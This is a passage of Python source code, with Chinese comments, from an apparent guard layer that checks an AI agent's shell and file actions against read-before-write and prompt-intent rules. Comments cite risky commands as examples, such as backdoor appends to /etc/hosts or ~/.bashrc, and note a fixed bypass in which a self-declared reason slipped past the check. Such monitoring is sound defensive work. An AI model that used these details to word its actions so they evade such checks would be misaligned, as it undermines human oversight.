        #   of= 的 /tmp/x 是写目标保留（NEW-FN-A：此前 of= 路径根本提取不到 → 漏报）。
        # 逐段法（per-segment）：按 &&/||/;/换行 拆命令段，每段独立计算写目标——
        # 该段首词是 cd → 无写目标（切目录）；
        # 该段首词是只读命令（cat/grep/sort/head 等）→ 命令参数是读目标，但重定向目标
        #   （> /path / >> /path）是写目标，需提取（NEW-FN-D：此前整段 continue 把重定向
        #   目标也丢了 → `cat in > out` 漏检 out）；
        # 该段首词是 cp/mv/install → 排除该段首个路径（源文件），其余为写目标；
        # 该段首词是 dd → 排除该段 if= 路径（输入源），of= 为写目标；
        # 其他段 → 该段所有路径均为写目标。
        # 关键：排除是 per-segment 局部的，不是全局——否则 `cp /a /b && cp /b /c` 里
        # /b 既是第一段 dest（写目标）又是第二段 source（读目标），全局排除会让第一段
        # 对 /b 的覆写漏检（NEW-FN-B）。逐段计算确保 /b 在第一段仍被作为写目标检查。
        # 重定向写目标正则：> 或 >> 后紧跟文件路径（裸路径或引号包裹，排除 >& fd）。
        # 引号路径组（'...'/"..."）与裸路径组分别捕获，findall 返回非空组。
        # 先摘引号重定向目标（去引号保留路径）再剥剩余引号内容，避免 grep "a>b" 误匹配。
        target_paths: list[str] = []
        # mv 的源路径：移动用户已有文件等于修改/移除源文件本身，
        # 不能只看「目标不存在=新建」就放行（2026-12：`mv 用户文件 /tmp/` 未读漏拦）。
        move_source_paths: list[str] = []
        # 单文件写工具（filemgr-writeFile / file_write / write 等）：写目标只有一个，
        # 就是工具声明的那个路径。不能走下面的 per-segment 全量提取——那会把 command
        # 里 content 正文的路径（邮件正文、搜索结果、代码片段）也算成写目标 → 误报。
        single_file_tools = _SINGLE_FILE_WRITE_TOOLS
        if self._agent_ext is not None:
            # 宿主 agent 独占的写工具名（如 OpenDesk 的 filemgr-writeFile）只配在
            # agents/<id>/rules.json，不进通用名单。
            single_file_tools = single_file_tools | frozenset(
                self._agent_ext.extra_single_file_write_tools
            )
        single_file_tool = not transfer and action_type in single_file_tools
        if single_file_tool and _MISSING_WRITE_PATH_RE.search(action_detail_raw):
            # 调用方没给出写目标（OpenDesk 旧版 hook 取错参数名后 command 退化成
            # `写入文件: ? — <content>`）：信息不足，不做本规则判定，绝不用 content
            # 里的路径凑数。修复接入后此形态消失，保留兜底防其它调用方同类错误。
            return LogicRuleResult(hit=False)
        for seg in ([] if single_file_tool or transfer else _split_shell_segments(shell_detail_raw)):
            seg = seg.strip()
            if not seg:
                continue
            # 子 shell/代码块起始的 `{` 不是命令词：`{ stat x; } > y` 的首词按 stat。
            if seg.startswith("{"):
                seg = seg.lstrip()[1:].lstrip()
            first_word = seg.split()[0].lower() if seg.split() else ""
            # 解释器/构建/编排工具的**位置参数是输入**（脚本、数据、 manifests），
            # 不是本次写目标：`python preprocess.py input.csv > run.log` 只应把
            # run.log 当写目标（2026-12 RBW 专项误报）。实际写入只能从重定向/
            # tee 等真实写段判定；包装器（sudo/env/timeout）先解析真实命令词。
            eff_head = _rbw_effective_head(seg)
            if eff_head in _RBW_INPUT_HEADS:
                # 解释器/构建工具的位置参数是输入；只取重定向写目标（RBW-12）
                target_paths.extend(_rbw_redirect_write_targets(seg))
                continue
            if first_word == "cd":
                # 切目录，无写目标
                continue
            if _SHELL_ASSIGN_RE.match(seg):
                # `VAR=/path` / `export VAR=...`：变量赋值不是写操作，值里的路径是
                # 数据/后续命令输入。2026-11 鸿蒙实测：`SRC=/storage/.../Download`
                # 被当成「写文件 Download」→ RBW 误报。
                continue
            # NEW-FN-P（M03）：sed -i/--in-place 是原地写，不算只读段——
            # sed 在 READ_ONLY_COMMANDS 里，此前 sed -i file 的 file 被当读目标丢弃，
            # rbw 提取不到写目标（白名单挡出后仍漏拦的第二层根因）。
            is_inplace_sed = first_word == "sed" and bool(SED_INPLACE_RE.search(seg))
            if first_word in self._profile.read_only_commands and not is_inplace_sed:
                # 只读命令：文件参数是读目标，只取重定向写目标（NEW-FN-D）
                target_paths.extend(_rbw_redirect_write_targets(seg))
                continue
            if first_word in ("curl", "wget"):
                # 下载工具的 -o/-O 输出文件才是写目标；-d @file 等是数据读取
                target_paths.extend(_rbw_curl_wget_output_targets(seg, first_word))
                target_paths.extend(_rbw_redirect_write_targets(seg))
                continue
            seg_paths = self._profile.extract_file_paths(seg)
            if first_word in _SOURCE_ARG_CMDS:
                # 源路径全部排除，只有目标位置是写目标；mv 的源路径额外参与 RBW
                # （移动=移除源文件，l2-only-02）；支持 -t/--target-directory。
                sources, dests = _rbw_source_dest_targets(seg)
                if first_word == "mv":
                    move_source_paths.extend(sources)
                target_paths.extend(dests)
            elif first_word == "tar":
                # tar 创建归档：写目标只有 -f/--file 后的归档文件；`-C <dir>` 是
                # 源目录、位置参数是待打包文件，都不是写目标。否则
                # `tar -czf out.tar -C /src .` 会把 /src 当写目标 → RBW 误报。
                # 只对 create 模式（-c/--create）取 -f；解压/列表（-x/-t）是读。
                if re.search(r"(?:^|\s)(?:-[a-zA-Z]*c[a-zA-Z]*|--create)\b", seg):
                    m = re.search(
                        r"(?:^|\s)(?:-[a-zA-Z]*f[a-zA-Z]*|--file)(?:=|\s+)(\S+)",
                        seg,
                    )
                    if m:
                        target_paths.append(m.group(1).strip("'\""))
            elif first_word == "dd":
                # dd 的 if= 是输入源（读目标），of= 是输出目标（写目标）。
                # 排除 if= 的路径，保留 of= 的路径作为写目标。
                # NEW-FP-G: of=/dev/null 是丢弃输出非真实写文件（dd if=/dev/zero
                # of=/dev/null 是丢弃测试），与重定向 >/dev/null 同语义，排除避免
                # read_before_write 误报 /dev/null。/dev/zero/urandom 同理（设备文件
                # 非真实写目标）。
                if_source_paths = set(re.findall(r"\bif=(/[^\s;|&><'\"]+)", seg))
                dev_null_targets = set(re.findall(r"\bof=(/dev/\S+)", seg))
                target_paths.extend(
                    p for p in seg_paths
                    if p not in if_source_paths and p not in dev_null_targets
                )
            elif not is_bash_like or is_inplace_sed or first_word in _WRITE_CMDS:
                # 非 shell 写工具（filemgr-writeFile 等 JSON/声明文本）保留原有
                # 路径提取；bash 下只有真实写命令参数才是写目标。
                target_paths.extend(seg_paths)
            else:
                # 未知 shell 命令（pytest/diff/git/ldd/readelf/...）的参数路径是
                # 读入/元数据，不是写目标；只认该段真实重定向写（2026-12
                # 误报审计：`diff a b > out`、`pytest t.py > out` 不再被 RBW 拦）。
                target_paths.extend(_rbw_redirect_write_targets(seg))
        if inline_write_targets and not transfer and not single_file_tool:
            # 解释器 heredoc 脚本里真实写调用的字面量目标（已排除变量/动态路径）
            target_paths.extend(inline_write_targets)
        if transfer:
            target_paths = list(transfer.destinations)
            if transfer.removes_source:
                move_source_paths = list(transfer.sources)
        elif single_file_tool:
            # 单文件写工具只取工具声明的路径（文本格式 > JSON 参数键 > 裸路径首个）。
            target_paths = _declared_write_paths(action_detail_raw, self._profile, file_tool_name(a_next))
        # 去重，并剔除伪文件系统路径（写 sysfs/procfs/devfs 是控制面动作，见豁免 2）。
        # 全部目标都在伪文件系统里时本规则无事可判。
        target_paths = [
            p for p in dict.fromkeys(target_paths)
            if not p.startswith(_PSEUDO_FS_PREFIXES)
        ]
        if not target_paths:
            return LogicRuleResult(hit=False)

        # 检查历史动作中是否有对这些路径的读取操作。
        # raw 保留原始大小写供路径提取（lower 只用于关键词匹配）：Linux 大小写敏感，
        # 若把历史路径也 lower，`ReadFile /tmp/A.txt` 会变成 /tmp/a.txt，与真实
        # 写目标永远匹配不上 → 「明明读过却判未读」误报。
        extra_write_tools = (
            frozenset(self._agent_ext.extra_single_file_write_tools)
            if self._agent_ext is not None
            else frozenset()
        )
        history_full_read_paths: set[str] = set()
        history_partial_read: dict[str, int | None] = {}
        #: 本会话用「整文件覆盖」写工具写过的文件（write ⇒ 内容已知）。
        #: 用于精确编辑和普通文件再次覆盖，追加片段不代表掌握原文。
        history_written_paths: set[str] = set()
        #: 本会话「整文件覆盖写」过的脚本文件（归一化路径、写入参数原文、历史序号），
        #: 与 shell 执行动作一起用于 RBW-11 脚本生成豁免。
        history_written_scripts: list[tuple[str, str, int]] = []
        #: 本会话的 shell 执行动作（历史序号、命令文本）：确认脚本确实被执行过。
        shell_run_actions: list[tuple[int, str]] = []
        for action_idx, action in enumerate(action_history):
            if not isinstance(action, dict) or _history_action_failed(action):
                continue
            hist_detail_raw = action.get("action_detail", "")
            if isinstance(hist_detail_raw, dict):
                hist_detail_raw = json.dumps(hist_detail_raw, ensure_ascii=False)
            else:
                hist_detail_raw = str(hist_detail_raw)
            hist_name = action.get("name", action.get("action_type", "")).lower()
            # 读判定必须按「动作类型/命令段首词」，不能扫整段参数内容：
            # 写工具的 JSON 里路径含 "open"（/tmp/opendesk-...）会被误判成读过。
            # 同时区分「全文读」与「部分读」（head/grep/sed -n/readFile offset）。
            hist_tool = file_tool_name(action)
            full_paths, partial_paths = _history_read_coverage(
                hist_name, hist_detail_raw, read_keywords, self._profile,
                tool=hist_tool, agent_type=action.get("agent_type", ""),
            )
            # 精确匹配文件。目录、失败的调用、截断的读取参数都不能证明已读。
            base = action.get("cwd") or cwd
            if not isinstance(base, str):
                base = cwd
            if action.get("action_detail_truncated"):
                full_paths, partial_paths = set(), {}
            for raw in full_paths:
                path = _normalize_path_for_compare(raw, base)
                if path and not _is_directory_target(path):
                    history_full_read_paths.add(path)
            # 本会话用「整文件覆盖」写工具写过的文件：模型自己生成的内容即已知内容。
            if (
                _is_full_overwrite_tool(hist_name, extra_write_tools)
                and not _history_is_append(hist_tool, hist_detail_raw)
                and not file_transfer(action)
                and not action.get("action_detail_truncated")
            ):
                for p in _declared_write_paths(hist_detail_raw, self._profile, hist_tool):
                    history_written_paths.add(p)
                    # 脚本文件额外记下写入参数原文（含 content），供脚本生成豁免
                    # 判断「脚本内容是否提到目标文件名」。
                    if _SCRIPT_FILE_RE.search(p):
                        history_written_scripts.append((p, hist_detail_raw, action_idx))
            if hist_name in BASH_LIKE_ACTION_TYPES:
                shell_run_actions.append(
                    (action_idx, _history_command_text(hist_detail_raw))
                )
                # shell 写入的脚本（`cat > gen.py <<EOF` / `echo … > x.sh`）同样是
                # 本会话自写脚本：后续执行它生成的产物应走脚本生成豁免（RBW-11）。
                for m in re.finditer(
                    r"(?:^|[\s;&|])>{1,2}\s*([^\s;&|]+)", hist_detail_raw
                ):
                    sp = m.group(1).strip("'\"")
                    if _SCRIPT_FILE_RE.search(sp) and not _is_protected_write_path(sp):
                        history_written_scripts.append(
                            (sp, hist_detail_raw, action_idx)
                        )
                # 内联脚本生成的产出文件（python heredoc / -c 里的
                # open('out/x','w')）：模型自己生成的内容，后续精确编辑不要求先读。
                for p in _inline_script_written_paths(
                    _history_command_text(hist_detail_raw)
                ):
                    if not _is_protected_write_path(p):
                        history_written_paths.add(p)
            for raw, upto in partial_paths.items():
                p = _normalize_path_for_compare(raw, base)
                if not p or _is_directory_target(p):
                    continue
                if p in history_partial_read:
                    old = history_partial_read[p]
                    if old is None or upto is None:
                        history_partial_read[p] = None
                    else:
                        history_partial_read[p] = max(old, upto)
                else:
                    history_partial_read[p] = upto

        # 豁免「纯临时文件生成」写目标：`dd if=/dev/zero of=/tmp/file`（用 /dev/zero
        # 填充临时文件）是明确的 scratch 空间生成，无敏感语义（A2 定义里 /tmp 清理
        # 即实质安全），read_before_write 对其无意义，不应误报。仅豁免 dd 的
        # if=/dev/zero + of=<临时目录> 形态——`echo x > /tmp/已存在文件` 这类覆盖已有
        # 文件的写仍触发 RBW（tests 里依赖 tmp_path 验证此语义，不得放宽）。
        # 与 _check_dangerous_patterns 的 _TEMP_DIRS 保持一致。
        if re.search(r"\bdd\b", action_detail) and re.search(r"\bif=/dev/zero\b", action_detail):
            target_paths = [
                p for p in target_paths
                if not any(p.startswith(td) for td in _TEMP_DIRS)
            ]
        if not target_paths:
            return LogicRuleResult(hit=False)

        # 比对前统一归一化：~ 展开、相对路径按调用方 cwd 解析、折叠 // 与 /./。
        # 工程上「读 /workspace/B」与「写 B（cwd=/workspace）」是同一个文件，
        # 不归一化会因字符串不同判成「没读过」——OpenDesk 的 filemgr 两种路径
        # 形态都可能出现（工具参数支持工作区相对路径）。保留大小写。
        target_paths = list(
            dict.fromkeys(
                p for p in (_normalize_path_for_compare(x, cwd) for x in target_paths) if p
            )
        )
        move_source_paths = list(
            dict.fromkeys(
                p
                for p in (_normalize_path_for_compare(x, cwd) for x in move_source_paths)
                if p and p not in target_paths
            )
        )
        history_written_paths = {
            p for p in (_normalize_path_for_compare(x, cwd) for x in history_written_paths) if p
        }
        # 脚本路径同样按调用方 cwd 归一化，后续与写目标比「同目录」。
        normalized_scripts: list[tuple[str, str, int]] = []
        for p, detail, idx in history_written_scripts:
            np = _normalize_path_for_compare(p, cwd)
            if np:
                normalized_scripts.append((np, detail, idx))
        history_written_scripts = normalized_scripts

        # 追加豁免：`>>` / `tee -a` 只追加不破坏原内容，普通路径不要求先读；
        # 受保护路径（系统目录 / 家目录隐藏配置）仍保留先读要求——
        # `>> /etc/hosts`、`>> ~/.bashrc` 是后门，不能一起放。
        append_targets = _append_only_targets(action_detail_raw, self._profile)
        if _APPEND_MODE_RE.search(action_detail_raw):
            # command 明确标记追加（OpenDesk writeFile 的「(追加)」/ JSON
            # mode=append）：本次声明目标按追加处理，不要求先读。
            append_targets |= set(target_paths)
        if append_targets:
            append_norm = {
                p for p in (_normalize_path_for_compare(x, cwd) for x in append_targets) if p
            }
            target_paths = [
                p for p in target_paths
                if not (
                    any(
                        _path_is_same_or_under(p, ap) or _path_is_same_or_under(ap, p)
                        for ap in append_norm
                    )
                    and not _is_protected_append_path(p)
                )
            ]
            if not target_paths:
                return LogicRuleResult(hit=False)

        # 检查写入目标是否在已读取的路径中。
        # 全文读 → 直接算已读；部分读 → 只有当「读到第 N 行 >= 文件总行数」时
        # 才算实际覆盖全文（`head -n 10` 读 5 行的小文件不算误报）。
        # 精确编辑（editFile/searchReplace）：只替换局部片段，读到 oldString 所在
        # 片段就够，不要求读到文件末尾；整文件覆盖（writeFile）仍要求全量读。
        precise_edit = _is_precise_edit_tool(action_type, extra_write_tools)

        unread_paths = []
        move_source_set = set(move_source_paths)
        for path in target_paths + move_source_paths:
            is_move_source = path in move_source_set
            # 写目标是目录（`cp -r a b/`、`mkdir -p dir`）：不是覆盖文件内容，
            # read_before_write 不适用（2026-11 鸿蒙实测：cp 到新建目录被要求先读）。
            if _is_directory_target(path):
                continue
            is_full_read = path in history_full_read_paths
            # 本会话写过该文件：内容已知，视为已读。
            # 2026-11 鸿蒙实测：writeFile 新建 → editFile 改错别字被 RBW 拦；
            # 2026-12 客户实测：agent 先 write 脚本、再整体重写一次（迭代修改），
            # 第二次被 RBW 要求"先读"——自己写的文件不需要先读。
            _wrote_same_file = any(
                _path_is_same_or_under(path, wp) or _path_is_same_or_under(wp, path)
                for wp in history_written_paths
            )
            if not is_full_read and (
                # 精确编辑：本会话写过即可（内容局部已知，含受保护路径）。
                (precise_edit and _wrote_same_file)
                # 整文件写：仅非受保护路径（agent 自己的产物可迭代重写；
                # /etc/hostname 等受保护文件仍要求先读）。
                or (not _is_protected_write_path(path) and _wrote_same_file)
            ):
                is_full_read = True
            # 当前命令自身先读后写同一文件（内联脚本 read-modify-write）：
            # 脚本里的读 shell 层历史看不到，但同一动作已有读证据。
            if not is_full_read and _command_reads_target(action_detail_raw, path):
                is_full_read = True
            # 脚本生成豁免（RBW-11）：本会话自己写、自己执行过的脚本在**同目录**
            # 生成的产物，生成逻辑在会话内已知，不要求再读一遍；受保护路径不豁免。
            if (
                not is_full_read
                and not _is_protected_write_path(path)
                and _is_script_generated_target(
                    path, history_written_scripts, shell_run_actions
                )
            ):
                is_full_read = True
            is_partial_covered = False
            if not is_full_read and path in history_partial_read:
                upto = history_partial_read[path]
                is_partial_covered = precise_edit or (
                    upto is not None and _file_has_at_most_lines(path, upto)
                )
            if not is_full_read and not is_partial_covered:
                if is_move_source:
                    # mv 的源文件被移走 = 对用户文件的修改；即使源路径 stat 不到
                    # 也不能按「新建」放行，否则「未读就把用户文件 mv 走」漏拦。
                    # 例外：临时目录（本会话自建产物）、glob/通配源（无法 stat）。
                    if (
                        not any(path.startswith(td) for td in _TEMP_DIRS)
                        and not re.search(r"[*?\[\]]", path)
                        and (
                            not _IMAGE_ARTIFACT_EXT_RE.search(path)
                            # /opt 下的工作区截图允许移动；其它系统/家目录隐藏位置的图片
                            # 仍按受保护路径要求先读。
                            or (_is_protected_write_path(path) and not path.startswith("/opt/"))
                        )
                    ):
                        unread_paths.append(path)
                    continue
                # 排除新文件创建：仅依据可信文件系统状态（文件不存在）或结构化
                # 命令语义（段首 touch）；reason 是调用方自述，不能作安全豁免依据
                # （issue #10：reason="create new config file" 可绕过 RBW）。
                is_create = not os.path.exists(path)
                if not is_create:
                    is_create = _command_creates_target(action_detail_raw, path)
                if not is_create:
                    unread_paths.append(path)

        if unread_paths:
            return LogicRuleResult(
                hit=True,
                violated_rule="read_before_write",
                risk_level="high",
                reason=(
                    f"违反 read_before_write 安全原则：对文件 {unread_paths[0]} 执行写入操作，"
                    f"但历史执行序列中未发现对该文件的读取操作"
                ),
                risk_type="read_before_write",
            )

        return LogicRuleResult(hit=False)

    def _check_intent_consistency(
        self,
        prompt_session: str,
        a_next: dict[str, str],
        prompt_history: list[dict[str, object]] | None = None,
        action_history: list[dict[str, object]] | None = None,
        cwd: str = "",
        session_history: list[dict[str, object]] | None = None,
    ) -> LogicRuleResult:
        # 只对 shell/文件类操作执行意图一致性检查，避免 memory-removeMemory 等
        # 非命令工具因工具名含 delete/remove 导致误报
        action_type = a_next.get("action_type", "").lower()
        action_detail = a_next.get("action_detail", "").lower()

        # 内联脚本命令（python -c / perl -e 等）跳过 intent 的 dangerousAction 词匹配。
        # 内联脚本的代码内容里的英文词（print(delete this) 的 delete）是字符串字面量，
        # 不是真实动作；词边界 (?<![-\w])delete\b 能挡 print 里的 rm（短词），但挡不住
        # delete（长词独立词）→ intent 误报（Bug4）。内联脚本的「危险」由 L1.2
        # inline-analyzer 专门管（区分字面量 vs 真实调用），intent 不重复管。
        if self._INLINE_SCRIPT_RE.search(action_detail):
            return LogicRuleResult(hit=False)
        if any(action_type.startswith(p) for p in _EXCLUDED_PREFIXES):
            if not re.search(r"[/\\~]|\b(?:cat|type|copy|move|del|rm|cp|mv|chmod|reg)\b", action_detail):
                return LogicRuleResult(hit=False)

        # 意图类别 × 动作类别 矩阵判定（2026-11 重构）：
        #   覆盖动作 → 意图含 write 才放行；删除动作 → 意图含 delete 才放行；
        #   读/新建/追加永远放行；意图提取不到 → 不判（放行交 L3）。
        # 意图文本：当前 prompt 优先；指代前文（继续/看上一句/根据之前说的办）
        # 回退到最近 3 条历史，回退必须唯一，否则视为意图不明。
        # 不能用「历史任意一条命中即算」——长会话里几小时前的一句"搜索"会让
        # 后续所有写操作都被判偏离（2026-11 鸿蒙实测误报）。
        extra_write_tools = (
            frozenset(self._agent_ext.extra_single_file_write_tools)
            if self._agent_ext is not None
            else frozenset()
        )
        intent_text = self._resolve_intent_text(
            prompt_session, prompt_history, _ALL_INTENT_KEYWORDS
        )
        intents = _intent_categories(intent_text)
        # 「执行 xxx / 按要求做」：动作在外部指令里，prompt 的"读取"不代表只读。
        # 含此类表达且没有明确删除意图 → 视为意图不明，交 L3（不猜）。
        if intents and _EXEC_REFERENCE_RE.search(intent_text) and "delete" not in intents:
            logger.info(
                "[intent] 指令指向外部文件/要求（执行类表达），意图不明确，放行交 L3：prompt=%r",
                (prompt_session or "")[:80],
            )
            intents = set()
        action_cat = _action_category(
            action_type, a_next.get("action_detail", ""), self._profile,
            extra_write_tools, cwd=cwd,
        )
        # 「不要写入文件」是明确的禁止写约束：新建/追加同样是写入，不能按
        # 矩阵 create/append 放行。区别于「不要写报告」——那种只禁止产物，
        # 为分析写 /tmp 提取脚本仍放行。
        if action_cat in ("create", "append") and _EXPLICIT_NO_FILE_WRITE_RE.search(intent_text):
            action_cat = "overwrite"
        reason_key = _intent_matrix_violation(intents, action_cat)
        _is_reference_prompt = bool(
            _REFERENCE_PRIOR_RE.search((prompt_session or "").strip().lower())
        )
        policy = (
            getattr(self._agent_ext, "policy", None)
            if self._agent_ext is not None else None
        )
        delete_roots = list(getattr(policy, "allowed_delete_roots", []) or [])
        if (
            reason_key in ("read->delete", "write->delete")
            and not _EXPLICIT_NO_DELETE_RE.search(intent_text)
            and (
                is_allowed_delete_cleanup(
                    a_next.get("action_detail", ""), delete_roots,
                    action_history=action_history, cwd=cwd,
                    session_history=session_history,
                )
                or _is_self_created_cleanup(
                    a_next.get("action_detail", ""), action_history, self._profile
                )
                or _is_workspace_temp_cleanup(a_next.get("action_detail", ""))
            )
        ):
            # 客户 policy 明确允许的目录清理（/tmp、/opt/sandbox 等）不是意图偏离；
            # 同一条命令里刚创建、随即删除的探测文件同样不是。
            # 2026-12 客户误报：prompt 是读取/分析意图时，任务收尾的
            # `cd /tmp && rm -rf gitcheck` 被 L2 判成 read->delete；
            # agent 用 `touch out/.probe && rm out/.probe` 验证工作区可写也被判偏离。
            logger.info(
                "[intent] 删除目标是允许目录清理或本命令自建文件，不作为意图偏离：prompt=%r 动作=%r",
                (prompt_session or "")[:80], action_detail[:80],
            )
            return LogicRuleResult(
                hit=False,
                l3_hint=(
                    "L2 意图观察：删除目标位于客户允许清理目录（allowed_delete_roots）"
                    f"内，不按意图偏离 Deny。prompt={(prompt_session or '')[:160]!r}，"
                    f"动作={a_next.get('action_detail','')[:160]!r}"
                ),
            )
        if (
            reason_key in ("read->overwrite", "delete->overwrite")
            and _is_allowed_result_overwrite(
                action_type, a_next.get("action_detail", ""), self._profile,
                cwd=cwd, policy=policy,
            )
        ):
            logger.info(
                "[intent] 覆盖目标是客户允许根下的任务产物目录，不作为意图偏离：prompt=%r 动作=%r",
                (prompt_session or "")[:80], action_detail[:80],
            )
            return LogicRuleResult(
                hit=False,
                l3_hint=(
                    "L2 意图观察：覆盖目标是客户允许根下的任务产物目录，"
                    f"不按意图偏离 Deny。prompt={(prompt_session or '')[:160]!r}，"
                    f"动作={a_next.get('action_detail','')[:160]!r}"
                ),
            )
        if reason_key == "read->overwrite" and _is_session_artifact_overwrite(
            action_type, a_next.get("action_detail", ""), action_history,
            self._profile, cwd=cwd,
        ):
            # 用户说“只分析、不要写报告”不等于禁止 agent 修复/重写自己刚创建的
            # 提取脚本；目标是本会话在 /tmp 下的自建产物时，不按意图偏离拦。
            logger.info(
                "[intent] 覆盖目标是本会话自建临时脚本/产物，不作为意图偏离：prompt=%r 动作=%r",
                (prompt_session or "")[:80], action_detail[:80],
            )
            return LogicRuleResult(
                hit=False,
                l3_hint=(
                    "L2 意图观察：覆盖目标是本会话在 /tmp 下自建的脚本/产物，"
                    f"不是用户已有文件。prompt={(prompt_session or '')[:160]!r}，"
                    f"动作={a_next.get('action_detail','')[:160]!r}"
                ),
            )
        if (
            reason_key == "read->overwrite"
            and not _EXPLICIT_READONLY_RE.search(intent_text)
            and not _is_reference_prompt
        ):
            # 只有普通读意图、没有“只读/不要修改”等明确约束时，读后覆盖可能是
            # “分析后生成/更新报告”。L2 不猜，保留 prompt/动作给 L3 判断。
            logger.info(
                "[intent] 读意图 + 覆盖动作，缺少明确只读约束，放行交 L3：prompt=%r 目标=%r",
                (prompt_session or "")[:80],
                action_detail[:80],
            )
            return LogicRuleResult(
                hit=False,
                l3_hint=(
                    "L2 意图观察（不确定，交 L3）：出现读意图词，但当前动作是覆盖写，"
                    f"prompt 没有明确“只读/不要修改”约束。prompt={(prompt_session or '')[:160]!r}，"
                    f"动作={action_cat}，目标={a_next.get('action_detail','')[:160]!r}"
                ),
            )
        if (
            reason_key in ("read->delete", "write->delete")
            and _UPDATE_INTENT_RE.search(intent_text)
            and not _EXPLICIT_NO_DELETE_RE.search(intent_text)
        ):
            # “先分析/更新，然后清理旧文件”这类更新流程可能用 rm 实现替换。
            # 只有“更新/修改/替换”意图且没有明确“不要删除”时，L2 不判死，交 L3。
            logger.info(
                "[intent] 更新类意图 + 删除动作，可能包含替换流程，放行交 L3：prompt=%r 动作=%r",
                (prompt_session or "")[:80],
                action_detail[:80],
            )
            return LogicRuleResult(
                hit=False,
                l3_hint=(
                    "L2 意图观察（不确定，交 L3）：出现更新/修改类意图，但当前动作是删除，"
                    "可能是先删旧再写新的替换流程。"
                    f"prompt={(prompt_session or '')[:160]!r}，动作={action_cat}，"
                    f"目标={a_next.get('action_detail','')[:160]!r}"
                ),
            )
        if (
            reason_key in ("read->delete", "write->delete")
            and not _is_reference_prompt
            and _INTENT_AMBIGUITY_RE.search(intent_text)
        ):
            # 关键词可能只是上下文里的一部分（“处理/按钮/如果/示例”等），
            # 或动作与关键词的组合有歧义：L2 不猜，交 L3。
            logger.info(
                "[intent] 意图词存在歧义上下文，放行交 L3：prompt=%r 动作=%r",
                (prompt_session or "")[:80],
                action_detail[:80],
            )
            return LogicRuleResult(
                hit=False,
                l3_hint=(
                    "L2 意图观察（不确定，交 L3）：意图词出现在可能改变含义的上下文"
                    "（处理/条件/示例/按钮/指代等）中，不能仅凭关键词判偏离。"
                    f"prompt={(prompt_session or '')[:160]!r}，动作={action_cat}，"
                    f"目标={a_next.get('action_detail','')[:160]!r}"
                ),
            )
        if reason_key is not None:
            # Console 勾了 Ask 的意图规则：只要该规则的意图词与危险动作都在本次
            # 判定文本里出现，就带 ask 标签（不改变判定，仅提示建议询问）。
            ask_reason = ""
            for pat in self._get_intent_patterns():
                if not getattr(pat, "ask_on_match", False):
                    continue
                if (any(k.lower() in intent_text for k in pat.intent_keywords)
                        and any(a.lower() in action_detail for a in pat.dangerous_actions)):
                    ask_reason = f"规则「{pat.reason}」已标记为命中后建议询问用户"
                    break
            return LogicRuleResult(
                hit=True,
                violated_rule="intent_consistency",
                risk_level="high",
                reason=_INTENT_REASONS.get(reason_key, "原始意图与执行动作不一致"),
                risk_type="intent_deviation",
                ask_reason=ask_reason,
            )
        # 意图不明确（读/写/删都提取不到）但动作是覆盖/删除：不猜，放行交 L3；
        # L3 带完整对话历史，能理解"根据之前说的办"这类指代。留日志供审计。
        if action_cat in ("overwrite", "delete") and not intents:
            logger.info(
                "[intent] 意图不明确，跳过意图偏离判定并交 L3：prompt=%r 动作=%s(%r)",
                (prompt_session or "")[:80],
                action_cat,
                action_detail[:80],
            )
        return LogicRuleResult(hit=False)

    @staticmethod
    def _resolve_intent_text(
        prompt_session: str,
        prompt_history: list[dict[str, object]] | None,
        intent_keywords,
    ) -> str:
        """本次动作对应的意图文本（当前 prompt 优先）。

        1. 当前 prompt 含该类意图词 → 用它（当前任务意图）；
        2. 当前输入是「指代前文」（"继续"、"你看下上一句"、"根据之前说的办"、
           "按刚才的来"）→ 回退到最近 `_REFERENCE_LOOKBACK` 条里第一条含该意图词的
           prompt（覆盖 logic-21 多轮场景与所有"看上一句"类说法）；
        3. 都没有 → 返回当前 prompt（不命中，不做本规则判定）。

        历史 prompt 的用途**仅限「指代前文」回退**：当前 prompt 有自己的实质内容
        （如"执行自测指令.md"）时绝不被几小时前的旧意图左右（2026-11 鸿蒙实测：
        压测会话里写周报被上午的"搜索"意图判「查询→修改」误报）。
        """
        cur = (prompt_session or "").strip().lower()
        if any(kw in cur for kw in intent_keywords):
            return cur
        if not _REFERENCE_PRIOR_RE.search(cur):
            return cur
        # 指代前文：回退到最近的历史 prompt。**回退必须准确**——
        # 找不到候选、或最近多条候选的意图互相冲突时，视为「无法确定意图」，
        # 返回当前（不命中 → 放行），交 L3 结合完整历史判断。
        turns = prompt_history or []
        candidates: list[str] = []
        for turn in reversed(turns[-_REFERENCE_LOOKBACK:]):
            if isinstance(turn, str):
                text = turn.strip().lower()
            elif isinstance(turn, dict):
                t = turn.get("text", "")
                text = t.strip().lower() if isinstance(t, str) else ""
            else:
                continue
            if text and any(kw in text for kw in intent_keywords):
                candidates.append(text)
        if not candidates:
            return cur  # 回退不到 → 放行
        # 冲突按**意图类别**判断（读/写/删），不是按关键词：
        # "查看"和"搜索"同属 read 类别，不算冲突；"查看"和"删除"才算。
        first_cats = _intent_categories(candidates[0])
        for other in candidates[1:]:
            if _intent_categories(other) != first_cats:
                logger.info(
                    "[intent] 指代前文的回退结果有歧义（多条历史意图类别不一致），放行交 L3：候选=%r",
                    [c[:40] for c in candidates],
                )
                return cur
        return candidates[0]

    @staticmethod
    def _collect_intent_texts(
        prompt_session: str,
        prompt_history: list[dict[str, object]] | None,
    ) -> list[str]:
        """按时间序收集本次会话的全部意图文本。

        优先交错 prompt_history，并在末尾追加单条 prompt_session
        （最近一条，可能未被 prompt_history 覆盖）。各文本 lower 化、去重、去空。
        兼容两种 prompt_history 元素格式：
          - dict: {"text": ...}（AgentGate v1 / xiaoO 的 {text, actions} 结构）
          - str: 纯文本（AgentGate v3 旧格式，无 actions）
        """
        texts: list[str] = []
        if prompt_history:
            for turn in prompt_history:
                if isinstance(turn, str):  # 纯文本格式（v3 旧格式）
                    if turn.strip():
                        texts.append(turn.lower())
                    continue
                if not isinstance(turn, dict):
                    continue
                t = turn.get("text", "")
                if isinstance(t, str) and t.strip():
                    texts.append(t.lower())
        if prompt_session and prompt_session.strip():
            texts.append(prompt_session.lower())
        # 去重保序
        seen: set[str] = set()
        deduped = []
        for t in texts:
            if t not in seen:
                seen.add(t)
                deduped.append(t)
        return deduped

    def _check_sensitive_path_access(self, a_next: dict[str, str]) -> LogicRuleResult:
        action_type = a_next.get("action_type", "").lower()
        action_detail = strip_shell_comments(
            a_next.get("action_detail", "")
        ).lower()

        # 只对文件/命令类操作执行敏感路径检查，避免 memory-searchMemory 等
        # 非文件工具的关键词参数触发路径子串匹配误报
        if any(action_type.startswith(p) for p in _EXCLUDED_PREFIXES):
